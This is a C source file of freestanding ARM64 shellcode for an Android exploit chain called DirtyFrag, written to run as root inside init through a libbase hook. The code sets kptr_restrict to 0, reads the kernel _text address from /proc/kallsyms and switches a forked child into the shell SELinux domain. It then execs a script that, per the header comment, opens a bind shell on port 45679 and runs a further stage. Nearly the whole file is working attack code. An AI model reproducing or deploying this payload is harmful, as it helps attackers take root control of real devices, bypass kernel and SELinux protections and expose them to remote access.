// SPDX-License-Identifier: GPL-3.0-or-later
// Freestanding init-domain shellcode for DirtyFrag (libbase hook).
// Fires in init tid=1 (uid 0). Creates /dev/dfn mutex, sets kptr_restrict=0,
// reads the current _text address from /proc/kallsyms, forks, writes
// u:r:shell:s0 to /proc/self/attr/exec, then execs the on-device recovery
// script with _text as its argument:
//   /system/bin/sh /data/local/tmp/rw/boot_w1.sh <16-hex _text>
// The script starts the 45679 bind shell, builds the image-alias profile for
// this boot and runs GhostLock W1 on-device (no PC needed).
typedef unsigned long u64;
typedef long s64;
typedef unsigned int u32;
typedef unsigned short u16;
typedef unsigned char u8;

static inline s64 sys6(s64 n, s64 a, s64 b, s64 c, s64 d, s64 e, s64 f) {
    register s64 x0 __asm__("x0") = a, x1 __asm__("x1") = b, x2 __asm__("x2") = c,
                 x3 __asm__("x3") = d, x4 __asm__("x4") = e, x5 __asm__("x5") = f, x8 __asm__("x8") = n;
    __asm__ volatile("svc #0" : "+r"(x0) : "r"(x1), "r"(x2), "r"(x3), "r"(x4), "r"(x5), "r"(x8) : "memory");
    return x0;
}
static s64 sc0(s64 n) { return sys6(n, 0, 0, 0, 0, 0, 0); }
static s64 sc1(s64 n, s64 a) { return sys6(n, a, 0, 0, 0, 0, 0); }
static s64 sc3(s64 n, s64 a, s64 b, s64 c) { return sys6(n, a, b, c, 0, 0, 0); }
static s64 sc4(s64 n, s64 a, s64 b, s64 c, s64 d) { return sys6(n, a, b, c, d, 0, 0); }

static const char k_mutex[] = "/dev/dfn";
static const char k_kptr[] = "/proc/sys/kernel/kptr_restrict";
static const char k_kallsyms[] = "/proc/kallsyms";
static const char k_zero[] = "0";
static const char k_attr_exec[] = "/proc/self/attr/exec";
static const char k_ctx[] = "u:r:shell:s0";
static const char k_sh[] = "/system/bin/sh";
static const char k_script[] = "/data/local/tmp/rw/boot_w1.sh";

void agent_main(void) {
    if (sc0(174) != 0) return; // getuid() == 0
    if (sc0(178) != 1) return; // gettid() == 1 (init main thread)
    long m = sc4(56, -100, (long)k_mutex, 0x800c0, 0); // openat("/dev/dfn", O_CREAT|O_EXCL|O_CLOEXEC)
    if (m < 0) return; // already fired
    sc1(57, m); // close mutex fd

    // Make kallsyms show real addresses in init context
    long pfd = sc4(56, -100, (long)k_kptr, 1, 0); // O_WRONLY
    if (pfd >= 0) {
        sc3(64, pfd, (long)k_zero, 1);
        sc1(57, pfd);
    }

    // First line of /proc/kallsyms is: <16-hex _text> T _text
    char kbuf[24];
    kbuf[0] = 0;
    long kfd = sc4(56, -100, (long)k_kallsyms, 0, 0); // O_RDONLY
    if (kfd >= 0) {
        long klen = sc3(63, kfd, (long)kbuf, 17);
        sc1(57, kfd);
        if (klen < 16) kbuf[0] = 0;
    }
    kbuf[16] = 0;

    long pid = sys6(220, 17, 0, 0, 0, 0, 0); // clone(SIGCHLD, 0, ...): fork
    if (pid != 0) return; // parent (init tid=1) or error: return to caller

    // Child: request shell domain via attr/exec (needed under SELinux Enforcing)
    long afd = sc4(56, -100, (long)k_attr_exec, 1, 0); // O_WRONLY
    if (afd >= 0) {
        sc3(64, afd, (long)k_ctx, 13); // "u:r:shell:s0\0"
        sc1(57, afd);
    }

    char *argv[4];
    argv[0] = (char *)k_sh;
    argv[1] = (char *)k_script;
    argv[2] = kbuf; // 16-hex _text
    argv[3] = 0;
    char *envp[1];
    envp[0] = 0;
    sc3(221, (s64)k_sh, (s64)argv, (s64)envp); // execve
    sc1(93, 1);
    for (;;) { }
}
